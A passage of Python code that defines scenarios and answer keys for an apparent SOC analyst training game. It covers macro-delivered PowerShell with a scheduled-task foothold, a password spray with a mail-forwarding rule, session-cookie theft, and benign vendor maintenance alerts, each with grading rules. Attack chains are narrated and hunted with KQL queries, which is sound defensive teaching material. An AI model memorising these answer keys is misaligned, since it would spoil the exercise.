             "row_ids": ids["chg_2212"],
             "why": "The change calendar turns a frightening alert into expected work.",
             "how": 'ChangeRequests | where Title contains "archive"'},
        ],
        "decoys": [
            {"label": "The nightly backup on FS-01", "row_ids": ids["backup_job"],
             "why": "Routine, and it finished long before the renames started."},
            {"label": "Jon Hale's laptop", "row_ids": ids["jon_word"] + ids["jon_macro_ps"],
             "why": "A different device and a different alert (ALR-10491)."},
        ],
        "responses": {
            "required": [],
            "recommended": [],
            "none_needed": True,
            "harmful": {
                "isolate_host": "Cuts the file server off: dispatch stops, the warehouse can't print loading lists, and the 4 am "
                                "trucks queue up. For an approved job.",
                "disable_account": "Disabling the archive service account breaks an approved job halfway through.",
                "reset_password": "Resetting the archive service account's password breaks an approved job halfway through.",
                "revoke_sessions": "Kills the archive job's session halfway through, for planned work.",
            },
        },
        "feedback": {
            "TruePositive": "Not ransomware: the archive vendor's agent, started by a scheduled task Owen created for an approved "
                            "change, renaming files to its own archive extension. No ransom note, backups untouched.",
            "BenignPositive": "It happened, it matched the rule, and it was planned: Owen's archive job.",
            "FalsePositive": "The renames really happened, so the rule worked. Real but legitimate activity is Benign Positive.",
        },
        "lead_reactions": [
            {"when": {"picked": "isolate_host"},
             "text": "You isolated FS-01? Dispatch is down: the warehouse can't print loading lists and the 4 am trucks are "
                     "queuing. That was Owen's archive job, it's on the change calendar. Reconnecting it."},
            {"when": {"picked_any": CONTAINMENT},
             "text": "You've broken Owen's archive job halfway through by locking its service account. He'll have to rerun it on Monday."},
            {"when": {"chosen": "TruePositive"},
             "text": "Ransomware? That's Owen's archive job: an approved change, the vendor's tool started by a scheduled task, "
                     "no ransom note, backups untouched. Loud alert, harmless activity."},
            {"when": {"chosen": "FalsePositive"},
             "text": "The renames really happened; the archive job did them. Real but legitimate is Benign Positive."},
            {"when": {}, "text": "A High that screams ransomware and turns out to be the archive job. Checking before isolating was exactly right."},
        ],
        "carry": [
            {"when": {"picked": "isolate_host"}, "set": "fs01_isolated",
             "note": "You took the file server offline during an approved archive job; dispatch stopped for two hours."},
            {"when": {"picked_any": CONTAINMENT}, "set": "archive_broken",
             "note": "Owen's archive job broke halfway through; he has to rerun it."},
        ],
    }


def incident_jon(ids):
    jon = upn("jon.hale")
    return {
        "id": "ALR-10491",
        "arrives_at": "2026-12-12T03:00:52Z",
        "title": "Night-time PowerShell on a sales laptop",
        "alert": {
            "id": "ALR-10491", "rule": "PowerShell downloaded and ran a script from the internet",
            "severity": "Medium", "time": "2026-12-12T03:00:52Z", "user": jon, "host": "LAPTOP-JH09",
            "summary": f"On LAPTOP-JH09, powershell.exe downloaded a script from {C2_IP} and ran it. Discovery commands "
                       "followed within a minute.",
            "entities": [
                {"type": "Host", "value": "LAPTOP-JH09", "query": 'DeviceEvents | where DeviceName == "LAPTOP-JH09" | order by TimeGenerated desc'},
                {"type": "Account", "value": jon, "query": f'SigninLogs | where UserPrincipalName == "{jon}" | order by TimeGenerated desc'},
                {"type": "IP", "value": C2_IP, "query": f'DeviceEvents | where RemoteIP == "{C2_IP}"'},
            ],
        },
        "comments": [],
        "sla": MEDIUM_SLA,
        "playbook": {"name": "Suspicious process triage", "steps": [
            {"id": "pb1", "text": "Find the exact command behind the alert."},
            {"id": "pb2", "text": "Trace what started it, back to the beginning."},
            {"id": "pb3", "text": "Find out how it got onto the device."},
            {"id": "pb4", "text": "Check what it did and where it connected."},
            {"id": "pb5", "text": "Check the device's health."},
            {"id": "pb6", "text": "Contain the device first, then the account."}]},
        "truth": {
            "classification": "TruePositive",
            "summary": f"On Friday at 18:40 Jon Hale received a 'speaker agenda' for the Dublin summit he's travelling to, from "
                       f"a look-alike conference domain. He opened it on his laptop at 19:02 and enabled its macro, which "
                       f"started a hidden, encoded PowerShell command that downloaded a first stage from {C2_IP} and created a "
                       f"scheduled task, 'OneDrive Sync Helper', to run a download every night at 03:00. Tonight the task "
                       f"fired: the script ran whoami /all and listed the Domain Admins group, an attacker getting their "
                       f"bearings. Jon's laptop had missed the update that blocks macros in documents from the internet. "
                       f"Correct outcome: True Positive; isolate the laptop first, then reset Jon's password and revoke his "
                       f"sessions, block the lure's domain, and page the shift lead.",
            "timeline": [
                {"time": "2026-12-11T18:40:12Z", "text": "The 'speaker agenda' email arrives, with a macro-enabled attachment."},
                {"time": "2026-12-11T19:02:41Z", "text": "Jon opens it in Word on LAPTOP-JH09."},
                {"time": "2026-12-11T19:03:05Z", "text": f"Word starts hidden PowerShell, which downloads from {C2_IP}."},
                {"time": "2026-12-11T19:03:22Z", "text": "A scheduled task is planted to run every night at 03:00."},
                {"time": "2026-12-12T03:00:12Z", "text": "The task fires and downloads a script."},
                {"time": "2026-12-12T03:00:31Z", "text": "The script runs whoami /all and lists the Domain Admins group."},
                {"time": "2026-12-12T03:00:52Z", "text": "Alert fires."}],
            "techniques": [
                {"id": "T1566.001", "name": "Phishing: Spearphishing Attachment"},
                {"id": "T1204.002", "name": "User Execution: Malicious File"},
                {"id": "T1059.001", "name": "Command and Scripting Interpreter: PowerShell"},
                {"id": "T1053.005", "name": "Scheduled Task/Job: Scheduled Task"},
                {"id": "T1033", "name": "System Owner/User Discovery"},
                {"id": "T1069.002", "name": "Permission Groups Discovery: Domain Groups"},
            ],
        },
        "checkpoints": [
            {"id": "cp_command", "task": "Find the command behind the alert",
             "finding": f"At 03:00, PowerShell started by the Task Scheduler, hidden, downloading and running a script from {C2_IP}",
             "row_ids": ids["jon_task_run"],
             "why": "A hidden PowerShell window that downloads code and runs it straight from memory is a classic attacker "
                    "pattern, and no one is at the laptop at 3 am.",
             "how": 'DeviceEvents | where DeviceName == "LAPTOP-JH09" and FileName == "powershell.exe"'},
            {"id": "cp_persistence", "task": "Find what made it run at 3 am",
             "finding": "A scheduled task named 'OneDrive Sync Helper', created by PowerShell on Friday evening, runs the "
                        "download every night at 03:00",
             "row_ids": ids["jon_task"],
             "why": "A harmless-sounding task name is how attackers make their foothold survive reboots.",
             "how": 'DeviceEvents | where DeviceName == "LAPTOP-JH09" and ActionType == "ScheduledTaskCreated"'},
            {"id": "cp_macro", "task": "Trace it back to where it started",
             "finding": "On Friday at 19:03, Word started a hidden, encoded PowerShell command: a macro in the document Jon opened",
             "row_ids": ids["jon_macro_ps"] + ids["jon_word"],
             "why": "Word has no business starting PowerShell. An encoded command hides what it does; the decoded text shows a download.",
             "how": 'DeviceEvents | where DeviceName == "LAPTOP-JH09" and InitiatingProcess == "WINWORD.EXE"'},
            {"id": "cp_lure", "task": "Find out how it got onto the laptop",
             "finding": "A macro-enabled 'speaker agenda' from a look-alike conference domain, emailed to Jon on Friday evening",
             "row_ids": ids["jon_lure"] + ids["jon_file"],
             "why": "Attackers dress lures up as something you're expecting. Jon's Dublin trip made a conference agenda believable.",
             "how": f'EmailEvents | where RecipientAddress == "{jon}" | order by TimeGenerated desc'},
            {"id": "cp_recon", "task": "Check what the script did next",
             "finding": "It ran whoami /all and listed the Domain Admins group: an attacker working out where they are",
             "row_ids": ids["jon_recon"],
             "why": "Discovery right after a foothold means someone is planning their next move.",
             "how": 'DeviceEvents | where DeviceName == "LAPTOP-JH09" and InitiatingProcess == "powershell.exe"'},
            {"id": "cp_c2", "task": "Find where it connected",
             "finding": f"Outbound connections from PowerShell to {C2_IP}, on Friday evening and again tonight",
             "row_ids": ids["jon_c2"],
             "why": "The address the script talks to is the attacker's server: worth blocking and hunting for elsewhere.",
             "how": f'DeviceEvents | where RemoteIP == "{C2_IP}"'},
            {"id": "cp_device", "task": "Check the device's health",
             "finding": "LAPTOP-JH09 is non-compliant: it missed the update that blocks macros in documents from the internet",
             "row_ids": ids["jon_device"],
             "why": "The 'unrelated hygiene issue' from earlier in the week is how the macro got to run.",
             "how": 'Devices | where DeviceName == "LAPTOP-JH09"'},
        ],
        "decoys": [
            {"label": "The Teams update on Jon's laptop", "row_ids": ids["jon_teams_update"],
             "why": "Teams updating itself at lunchtime, as it does."},
            {"label": "The archive job on FS-01", "row_ids": ids["archive_renames"],
             "why": "A different device and a different alert (ALR-10488)."},
        ],
        "responses": {
            "required": ["isolate_host"],
            "recommended": ["reset_password", "revoke_sessions", "block_sender", "escalate"],
            "harmful": {
                "tune_rule": "This rule just caught a real attack. Tuning it would blind you to the next one.",
            },
            "why": {
                "isolate_host": "Cuts the attacker's script off from its server and stops it reaching anything else.",
                "reset_password": "The macro ran as Jon: assume anything his session could reach is exposed.",
                "revoke_sessions": "Any tokens the attacker grabbed from the laptop stop working.",
                "block_sender": "Stops more lures from the fake summit domain.",
                "escalate": "An attacker with a foothold on a company laptop is exactly what the shift lead wants to be woken for.",
            },
        },
        "feedback": {
            "TruePositive": "A real foothold: a macro, a planted scheduled task, a download at 3 am and discovery commands.",
            "BenignPositive": "Not benign: Word started hidden PowerShell from a document emailed by a look-alike domain, and "
                              "tonight it ran discovery commands.",
            "FalsePositive": "The rule fired on things that really happened, and they were malicious: True Positive.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? A Word macro started hidden PowerShell, planted a scheduled task, and tonight it pulled a script "
                     "and went looking for admins. That's an attacker with a foothold. I'm isolating the laptop now."},
            {"when": {"missed": "isolate_host"},
             "text": "You called it, but the laptop's still on the network with that task calling home every night. I'm "
                     "isolating it remotely. Contain first, write notes after."},
            {"when": {"picked": "tune_rule"},
             "text": "Good containment, but don't ask to tune the rule that just caught a real attacker."},
            {"when": {"picked": "escalate"},
             "text": "Thanks for the page. That's exactly what I want to be pulled out of a party for. Jon's laptop is isolated; "
                     "I'll call him in the morning."},
            {"when": {}, "text": "Good catch, and isolating the laptop was right. For an active foothold, page me next time, birthday or not."},
        ],
        "carry": [
            {"when": {"correct": False}, "set": "jon_compromise_missed",
             "note": "A real foothold on Jon's laptop was closed as harmless; it stayed online for the rest of the night."},
            {"when": {"correct": True, "missed": "isolate_host"}, "set": "jon_foothold_live",
             "note": "Jon's laptop stayed on the network until Morgan isolated it."},
            {"when": {"correct": True, "picked": "isolate_host"}, "set": "jon_contained",
             "note": "Jon's laptop was isolated before the attacker could move on."},
            {"when": {"correct": True, "not_picked": "revoke_sessions"}, "set": "jon_token_live",
             "note": "Jon's sessions weren't revoked, so anything the macro took from his browser still works."},
            {"when": {"not_picked": "block_sender"}, "set": "summit_domain_open",
             "note": "The fake summit domain wasn't blocked, so it can still send lures."},
        ],
    }


# --- Night 4 incidents ---------------------------------------------------------------------

def incident_kestrel(ids):
    vendor = upn("v-kestrel")
    return {
        "id": "ALR-10502",
        "arrives_at": "2026-12-13T02:10:50Z",
        "title": "New admin account on the portal database",
        "alert": {
            "id": "ALR-10502", "rule": "A new local administrator account was created on a server",
            "severity": "Medium", "time": "2026-12-13T02:10:50Z", "user": "kestrel_tmp", "host": "WP-DB01",
            "summary": "On WP-DB01, the Warehouse Portal's database server, a new local account kestrel_tmp was created and "
                       "added to the Administrators group at 02:06. Attackers often create admin accounts to keep "
                       "their access.",
            "entities": [
                {"type": "Host", "value": "WP-DB01", "query": 'DeviceEvents | where DeviceName == "WP-DB01" | order by TimeGenerated desc'},
                {"type": "Account", "value": "kestrel_tmp", "query": 'DeviceEvents | where AccountName == "kestrel_tmp"'},
                {"type": "Account", "value": vendor, "query": f'SigninLogs | where UserPrincipalName == "{vendor}"'},
            ],
        },
        "comments": [{"author": "Priya Shah (evening shift)", "time": "2026-12-13T02:26:00Z",
                      "text": "Came in near handover. I think it's the portal upgrade, but I haven't checked. Left it for you."}],
        "sla": MEDIUM_SLA,
        "playbook": CHANGE_PLAYBOOK,
        "truth": {
            "classification": "BenignPositive",
            "summary": "Kestrel Systems, the Warehouse Portal vendor, upgraded the portal tonight under the approved change "
                       "CHG-2201. Their engineer signed in through the vendor access gateway from Kestrel's office in Leeds "
                       "with MFA at 01:58, stopped the portal at 02:03 and, as their runbook says, created a temporary "
                       "local admin account, kestrel_tmp, on the database server to run the signed upgrade tool. The rule "
                       "fired correctly: a new admin account really was created. But it was planned, inside the change "
                       "window, from the expected account and place, and the account was deleted at 03:52 when the upgrade "
                       "finished. Correct outcome: Benign Positive, no action, and no need to wake the on-call manager.",
            "timeline": [
                {"time": "2026-12-12T11:02:00Z", "text": "Warehouse Systems reminds everyone about tonight's maintenance."},
                {"time": "2026-12-13T01:58:12Z", "text": "Kestrel's engineer signs in through the vendor gateway, with MFA."},
                {"time": "2026-12-13T02:03:05Z", "text": "The portal service is stopped for the upgrade."},
                {"time": "2026-12-13T02:06:18Z", "text": "The runbook creates kestrel_tmp and makes it a local admin."},
                {"time": "2026-12-13T02:09:44Z", "text": "kestrel_tmp runs Kestrel's signed upgrade tool."},
                {"time": "2026-12-13T02:10:50Z", "text": "Alert fires."},
                {"time": "2026-12-13T03:52:40Z", "text": "The upgrade done, kestrel_tmp is deleted and the portal restarts."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_created", "task": "Find the account that was created, and who created it",
             "finding": "kestrel_tmp, created and made a local admin at 02:06 by the vendor account v-kestrel",
             "row_ids": ids["kestrel_tmp"],
             "why": "Who made the account matters more than the account itself: here it's the vendor's own account.",
             "how": 'DeviceEvents | where DeviceName == "WP-DB01" and ActionType startswith "User"'},
            {"id": "cp_vendor", "task": "Check how the vendor got in",
             "finding": "v-kestrel signed in through the vendor access gateway from Kestrel's office in Leeds, with MFA, at 01:58",
             "row_ids": ids["kestrel_signin"] + ids["kestrel_logon"],
             "why": "The expected account, from the expected place, through the expected door, just before the window.",
             "how": f'SigninLogs | where UserPrincipalName == "{vendor}"'},
            {"id": "cp_work", "task": "See what the new account was used for",
             "finding": "Kestrel's signed upgrade tool, 7.3.2 to 7.4.0, after the portal service was stopped at 02:03",
             "row_ids": ids["kestrel_upgrade"] + ids["kestrel_stop"],
             "why": "A temporary admin account that runs the vendor's signed installer is doing what the change says.",
             "how": 'DeviceEvents | where AccountName == "kestrel_tmp"'},
            {"id": "cp_change", "task": "Check whether it was planned",
             "finding": "CHG-2201: Kestrel's remote upgrade tonight, 02:00 to 04:00, including the temporary kestrel_tmp account",
             "row_ids": ids["chg_2201"] + ["m-23"],
             "why": "The change even names the account. A planned change can still be abused, which is why you checked "
                    "the rest too.",
             "how": 'ChangeRequests | where Title contains "Warehouse Portal"',
             "how_alt": "Or: Warehouse Systems' reminder about tonight's maintenance, in Mail."},
        ],
        "decoys": [
            {"label": "Dev's kiosk failing to reach the portal", "row_ids": ids["kiosk_retry"],
             "why": "The outage everyone was told about, not part of the account change."},
            {"label": "The nightly backup on FS-01", "row_ids": ids["backup_sun"],
             "why": "Routine, on a different server."},
        ],
        "responses": {
            "required": [],
            "recommended": [],
            "none_needed": True,
            "harmful": {
                "isolate_host": "Cutting the database server off in the middle of the upgrade leaves the portal half-upgraded "
                                "for the morning shift.",
                "disable_account": "Locking out the vendor's account stalls an approved upgrade halfway.",
                "reset_password": "Resetting the vendor account's password stalls an approved upgrade halfway.",
                "revoke_sessions": "Kicks the vendor's engineer out in the middle of an approved upgrade.",
                "escalate": "Waking the on-call manager at 2 am for maintenance that's on the change calendar.",
            },
        },
        "feedback": {
            "TruePositive": "Not an intruder: the vendor's runbook account, created by the vendor's own account inside the "
                            "approved change window, and deleted when the upgrade finished.",
            "BenignPositive": "It happened, it matched the rule, and it was planned: Kestrel's upgrade under CHG-2201.",
            "FalsePositive": "The account really was created, so the rule was right. Real but legitimate is Benign Positive.",
        },
        "lead_reactions": [
            {"when": {"picked": "isolate_host"},
             "text": "You isolated the portal database halfway through Kestrel's upgrade. It came back half-upgraded and "
                     "dispatch ran on paper until eleven on Monday."},
            {"when": {"picked": "escalate"},
             "text": "You woke Ravi at two in the morning for maintenance that's in the change calendar and in Priya's "
                     "handover. He was polite about it. Just."},
            {"when": {"picked_any": CONTAINMENT},
             "text": "Locking Kestrel's account stalled the upgrade halfway; they finished it on Monday morning."},
            {"when": {"chosen": "TruePositive"},
             "text": "A temporary admin account from the vendor's runbook, inside the change window, from their own office "
                     "with MFA. That's the plan working, not an intruder."},
            {"when": {"chosen": "FalsePositive"},
             "text": "The account really was created; the rule was right. Real but legitimate is Benign Positive."},
            {"when": {}, "text": "A new admin account at 2 am deserves a hard look. You found the change behind it and left "
                                 "the upgrade alone. Good."},
        ],
        "carry": [
            {"when": {"picked": "isolate_host"}, "set": "portal_upgrade_broken",
             "note": "The portal database was cut off mid-upgrade; dispatch ran on paper into Monday."},
            {"when": {"picked": "escalate"}, "set": "ravi_woken_for_nothing",
             "note": "Ravi was woken at 2 am for planned maintenance."},
            {"when": {"picked_any": CONTAINMENT}, "set": "kestrel_locked_out",
             "note": "Kestrel's upgrade stalled when their account was locked; they finished on Monday."},
        ],
    }


def incident_spray(ids, tables):
    tom, clara = upn("tom.bryce"), upn("clara.voss")
    alert_time = "2026-12-13T02:52:40Z"
    rows = {r["_id"]: r for r in tables["SigninLogs"]}
    tom_rows = [rows[i] for i in ids["spray_tom"]]
    success = rows[ids["spray_success"][0]]
    first = min(rows[i]["TimeGenerated"] for i in ids["spray_attempts"] + ids["spray_tom"])
    return {
        "id": "ALR-10505",
        "arrives_at": alert_time,
        "title": "Failed sign-ins for the fleet coordinator, again",
        "alert": {
            "id": "ALR-10505", "rule": "Multiple failed sign-ins for one user",
            "severity": "Low", "time": alert_time, "user": tom, "host": "-",
            "summary": f"{len(tom_rows)} failed sign-ins for {tom} in the last hour, most recently from "
                       f"{tom_rows[-1]['IPAddress']} (Amsterdam, NL) via Exchange Online (IMAP4).",
            "entities": [
                {"type": "Account", "value": tom, "query": f'SigninLogs | where UserPrincipalName == "{tom}" | order by TimeGenerated desc'},
                {"type": "IP", "value": tom_rows[-1]["IPAddress"], "query": f'SigninLogs | where IPAddress == "{tom_rows[-1]["IPAddress"]}"'},
            ],
        },
        "comments": [{"author": "Nightjar (automatic)", "time": alert_time,
                      "text": "Similar to ALR-10469, closed as Benign Positive on 11 Dec: \"Old phone retrying an expired "
                              "password. Tracked in INC-5521.\""}],
        "sla": LOW_SLA,
        "playbook": SUSPICIOUS_SIGNIN_PLAYBOOK,
        "truth": {
            "classification": "TruePositive",
            "summary": f"A password spray, hiding behind Tom's familiar noise. From {first[11:16]}, servers at a hosting "
                       f"provider in Amsterdam ({SPRAY_IPS[0]} to {SPRAY_IPS[-1]}) tried two common passwords against ten "
                       f"accounts over IMAP, a few minutes apart, to stay under lockout limits. Tom's account was one of the "
                       f"ten, which is why his alert fired; his old phone (INC-5521) had been fixed on Friday. In the third "
                       f"round, at {success['TimeGenerated'][11:19]}, Clara Voss's password worked: Customer Service's old "
                       f"mail apps still use IMAP, which never asks for MFA. Within minutes the attacker added an inbox rule "
                       f"forwarding all her mail to a drop box at {DROP_DOMAIN}, and synced hundreds of messages. Correct "
                       f"outcome: True Positive; reset Clara's password, revoke her sessions, remove the forwarding rule, "
                       f"and escalate to the on-call manager.",
            "timeline": [
                {"time": "2026-12-11T10:15:00Z", "text": "IT closes INC-5521: Tom's old phone is fixed."},
                {"time": first, "text": "The spray starts: ten accounts, one password, over IMAP."},
                {"time": tom_rows[0]["TimeGenerated"], "text": "Tom's account fails, as do the other nine."},
                {"time": success["TimeGenerated"], "text": "Third round: Clara Voss's password works, without MFA."},
                {"time": "2026-12-13T02:44:50Z", "text": f"A rule forwards all Clara's mail to {DROP_DOMAIN}."},
                {"time": "2026-12-13T02:46:12Z", "text": "The attacker syncs 312 of her messages."},
                {"time": alert_time, "text": "Alert fires, on Tom's account."}],
            "techniques": [
                {"id": "T1110.003", "name": "Brute Force: Password Spraying"},
                {"id": "T1078.004", "name": "Valid Accounts: Cloud Accounts"},
                {"id": "T1114.003", "name": "Email Collection: Email Forwarding Rule"},
            ],
        },
        "checkpoints": [
            {"id": "cp_not_phone", "task": "Check where tonight's failures came from",
             "finding": f"From {SPRAY_IPS[0]}-{SPRAY_IPS[-1][-3:]}, a hosting provider in Amsterdam, over IMAP: not Tom's old "
                        f"phone ({TOM_PHONE_IP}, ActiveSync)",
             "row_ids": ids["spray_tom"],
             "why": "Same city, different addresses and a different app. Familiar noise is exactly what an attacker can hide in.",
             "how": f'SigninLogs | where UserPrincipalName == "{tom}" | order by TimeGenerated desc'},
            {"id": "cp_known", "task": "Find out what became of Tom's old phone",
             "finding": "INC-5521 was closed on Friday: Tom removed the old account from his phone and the failures stopped",
             "row_ids": ["m-16", "m-18", "m-19"],
             "why": "Last week's explanation no longer fits. The automatic 'similar to' note was wrong.",
             "how_mail": "Mail: the IT Service Desk's note closing INC-5521 on Friday, or Priya's Saturday handover."},
            {"id": "cp_spray", "task": "Find out who else the same addresses tried",
             "finding": "Ten accounts, a few minutes apart, two or three attempts each: a password spray",
             "row_ids": ids["spray_attempts"],
             "why": "One or two guesses per account, spread out, stays under lockout limits. Looking across accounts shows it.",
             "how": 'SigninLogs | where IPAddress startswith "192.0.2.16" | order by TimeGenerated asc'},
            {"id": "cp_success", "task": "Find out whether any attempt worked",
             "finding": f"Clara Voss's password worked at {success['TimeGenerated'][11:19]}, over IMAP, which never asks for MFA",
             "row_ids": ids["spray_success"],
             "why": "One success among dozens of failures is the whole point of a spray. Old protocols without MFA are the weak spot.",
             "how": 'SigninLogs | where IPAddress startswith "192.0.2.16" and ResultType == 0'},
            {"id": "cp_rule", "task": "See what the attacker did with the account",
             "finding": f"An inbox rule forwarding all Clara's mail to {DROP_DOMAIN}, and 312 messages synced",
             "row_ids": ids["spray_rule"] + ids["spray_access"] + ids["spray_forward"],
             "why": "A forwarding rule keeps leaking mail even after the password is reset, so it must be removed.",
             "how": f'MailboxAuditLogs | where UserId == "{clara}"'},
        ],
        "decoys": [
            {"label": "Clara's newsletter rule", "row_ids": ids["clara_rule"],
             "why": "An old, harmless rule from the office; tonight's forwards everything outside."},
            {"label": "Clara reading her mail at home on Saturday", "row_ids": ids["clara_home"],
             "why": "Clara herself, from home, with MFA: her normal pattern."},
        ],
        "responses": {
            "required": ["reset_password", "revoke_sessions", "remove_rule", "escalate"],
            "recommended": ["notify_users"],
            "harmful": {
                "tune_rule": "This rule just caught a real spray. Tuning it would hide the next one.",
                "isolate_host": "No company device was involved: the attacker signs in from their own servers.",
            },
            "why": {
                "reset_password": "The attacker knows Clara's password.",
                "revoke_sessions": "Her IMAP session keeps syncing mail until it's revoked.",
                "remove_rule": "The forwarding rule keeps leaking her mail even after a password reset.",
                "escalate": "A successful attack on a company account, with mail leaving the building: Ravi's call.",
                "notify_users": "Nine more people were sprayed; they should check their passwords aren't the common ones.",
            },
        },
        "feedback": {
            "TruePositive": "A password spray that got into Clara's account, hidden behind Tom's old noise.",
            "BenignPositive": "Not Tom's phone, which was fixed on Friday: a spray from a hosting provider against ten "
                              "accounts, and one of them opened.",
            "FalsePositive": "The failures really happened, and they were an attack: True Positive.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? Tom's old phone was fixed on Friday. Those failures came from a hosting provider in "
                     "Amsterdam, against ten accounts, and Clara's opened. Her mail was forwarding to a drop box until the "
                     "day shift caught it."},
            {"when": {"missed": "remove_rule"},
             "text": "You contained Clara's account, but the forwarding rule stayed, so her mail kept going out until the "
                     "day shift removed it."},
            {"when": {"missed": "revoke_sessions"},
             "text": "Clara's password was reset but her session wasn't revoked: the attacker kept syncing her mail for "
                     "another hour."},
            {"when": {"missed": "escalate"},
             "text": "Good catch on the spray. But a successful attack on our accounts is exactly what Ravi is on call "
                     "for, and he heard about it from the day shift."},
            {"when": {"picked": "tune_rule"},
             "text": "Good containment, but don't ask to tune the rule that just caught a real spray."},
            {"when": {}, "text": "A spray hiding behind Tom's old noise, caught on your own and escalated to Ravi. That's "
                                 "Tier 2 work."},
        ],
        "carry": [
            {"when": {"correct": False}, "set": "spray_missed",
             "note": "A password spray got into Clara Voss's account and went unnoticed overnight."},
            {"when": {"correct": True, "missed": "remove_rule"}, "set": "clara_forwarding_live",
             "note": "Clara's forwarding rule leaked her mail until the day shift removed it."},
            {"when": {"correct": True, "picked": "escalate"}, "set": "ravi_informed",
             "note": "You escalated the spray to Ravi, who handled Customer Service on Monday."},
        ],
    }


def incident_jon_token(ids):
    jon = upn("jon.hale")
    return {
        "id": "ALR-10508",
        "if_any": JON_TOKEN["if_any"],
        "arrives_at": "2026-12-13T03:41:30Z",
        "title": "Sign-in from a known-bad address",
        "alert": {
            "id": "ALR-10508", "rule": "Sign-in from an address on a threat intelligence list",
            "severity": "Medium", "time": "2026-12-13T03:41:30Z", "user": jon, "host": "-",
            "summary": f"{jon} signed in to Outlook at 03:36 from {C2_IP}, which threat intelligence lists as malicious.",
            "entities": [
                {"type": "Account", "value": jon, "query": f'SigninLogs | where UserPrincipalName == "{jon}" | order by TimeGenerated desc'},
                {"type": "IP", "value": C2_IP, "query": f'SigninLogs | where IPAddress == "{C2_IP}"'},
            ],
        },
        "comments": [],
        "sla": MEDIUM_SLA,
        "playbook": SUSPICIOUS_SIGNIN_PLAYBOOK,
        "truth": {
            "classification": "TruePositive",
            "summary": f"The long tail of Friday's macro. When Jon opened the fake speaker agenda, the attacker's script ran "
                       f"in his browser's account and took his session cookie. His laptop was isolated on Saturday, but his "
                       f"sessions were never revoked, so the cookie still worked: no password, no MFA prompt. Tonight "
                       f"someone used it from the same server as Friday's download ({C2_IP}), searched his mailbox for "
                       f"pricing and contracts, and mailed a 2027 price list to a drop box at {DROP_DOMAIN}, the same "
                       f"service Clara's forwarding rule fed tonight. Correct outcome: True Positive; revoke Jon's sessions "
                       f"and reset his password, and escalate: customer pricing has left the company.",
            "timeline": [
                {"time": "2026-12-11T19:03:05Z", "text": f"Friday: the macro's PowerShell talks to {C2_IP}."},
                {"time": "2026-12-13T03:36:10Z", "text": "Jon's stolen session signs in, with no MFA prompt."},
                {"time": "2026-12-13T03:38:44Z", "text": "His mailbox is searched for pricing and contracts."},
                {"time": "2026-12-13T03:40:05Z", "text": f"A 2027 price list is mailed to {DROP_DOMAIN}."},
                {"time": "2026-12-13T03:41:30Z", "text": "Alert fires."}],
            "techniques": [
                {"id": "T1539", "name": "Steal Web Session Cookie"},
                {"id": "T1550.004", "name": "Use Alternate Authentication Material: Web Session Cookie"},
                {"id": "T1114.002", "name": "Email Collection: Remote Email Collection"},
            ],
        },
        "checkpoints": [
            {"id": "cp_signin", "task": "Find the sign-in behind the alert",
             "finding": f"Outlook from {C2_IP} at 03:36, 'MFA requirement satisfied by claim in the token', on no "
                        f"registered device",
             "row_ids": ids["jon_token"],
             "why": "No password typed, no MFA prompt: someone is replaying a stolen session, not signing in.",
             "how": f'SigninLogs | where IPAddress == "{C2_IP}"'},
            {"id": "cp_link", "task": "Connect the address to Friday's attack",
             "finding": f"{C2_IP} is the server the macro on Jon's laptop downloaded from on Friday",
             "row_ids": ids["jon_c2"],
             "why": "Same attacker, coming back through a door nobody closed.",
             "how": f'DeviceEvents | where RemoteIP == "{C2_IP}"'},
            {"id": "cp_search", "task": "Find out what they looked for",
             "finding": "Searches for pricing, contracts and rates, and 37 customer emails opened",
             "row_ids": ids["jon_search"],
             "why": "This is what they came for: commercial information worth selling or using.",
             "how": f'MailboxAuditLogs | where UserId == "{jon}"'},
            {"id": "cp_exfil", "task": "Find out what left the company",
             "finding": f"A 2027 price list for Brightwater Foods, mailed to {DROP_DOMAIN}",
             "row_ids": ids["jon_exfil"],
             "why": "Data has left: this is no longer only about locking the door, someone has to deal with the customer.",
             "how": f'EmailEvents | where SenderAddress == "{jon}" | order by TimeGenerated desc'},
        ],
        "decoys": [
            {"label": "Jon reading his mail at home on Saturday", "row_ids": ids["jon_weekend"],
             "why": "Jon himself, from home, with MFA."},
        ],
        "responses": {
            "required": ["revoke_sessions", "reset_password", "escalate"],
            "recommended": ["disable_account"],
            "harmful": {
                "tune_rule": "The threat intel match just caught a real intruder. Don't tune it away.",
            },
            "why": {
                "revoke_sessions": "The stolen cookie keeps working until the sessions are revoked: a reset alone won't do.",
                "reset_password": "Whatever else the macro took, assume his password is known too.",
                "escalate": "Customer pricing has left the company: Ravi needs to know tonight.",
                "disable_account": "Jon's away from work until his trip; keeping his account off for now is reasonable.",
            },
        },
        "feedback": {
            "TruePositive": "Jon's stolen session, used from Friday's attacker server to take customer pricing.",
            "BenignPositive": "Not Jon: no password, no MFA prompt, from the server Friday's macro downloaded from, "
                              "searching for pricing.",
            "FalsePositive": "The sign-in really happened, from a known-bad address, and data left: True Positive.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? A sign-in from the same server as Friday's macro, with a stolen token, searching for pricing "
                     "and mailing it out. That was Jon's session, and the price list is gone."},
            {"when": {"missed": "revoke_sessions"},
             "text": "You reset Jon's password, but a stolen session doesn't care about passwords. It kept working until "
                     "the day shift revoked it."},
            {"when": {"missed": "escalate"},
             "text": "Customer pricing left the company. Ravi needed that call tonight, not from the day shift."},
            {"when": {}, "text": "The macro's long tail: a session stolen on Friday, used on Sunday. You shut it down and got "
                                 "Ravi involved. Revoke sessions every time, and this wouldn't have happened."},
        ],
        "carry": [
            {"when": {"correct": False}, "set": "pricing_leak_missed",
             "note": "Customer pricing was mailed out of Jon's account, and nobody noticed overnight."},
            {"when": {"correct": True, "picked": "revoke_sessions"}, "set": "jon_session_killed",
             "clear": ["jon_token_live"], "note": "Jon's stolen session was finally revoked."},
        ],
    }


def incident_second_lure(ids):
    lena = upn("lena.marsh")
    return {
        "id": "ALR-10506",
        "if": "summit_domain_open",
        "arrives_at": "2026-12-13T03:21:15Z",
        "title": "Macro attachment for Lena",
        "alert": {
            "id": "ALR-10506", "rule": "Macro-enabled attachment from a newly registered domain",
            "severity": "Low", "time": "2026-12-13T03:21:15Z", "user": lena, "host": "-",
            "summary": f"An email with a macro-enabled attachment ({LURE2_FILE}) from {LURE_SENDER}, a domain registered "
                       f"this month, was delivered to {lena} at 03:20.",
            "entities": [
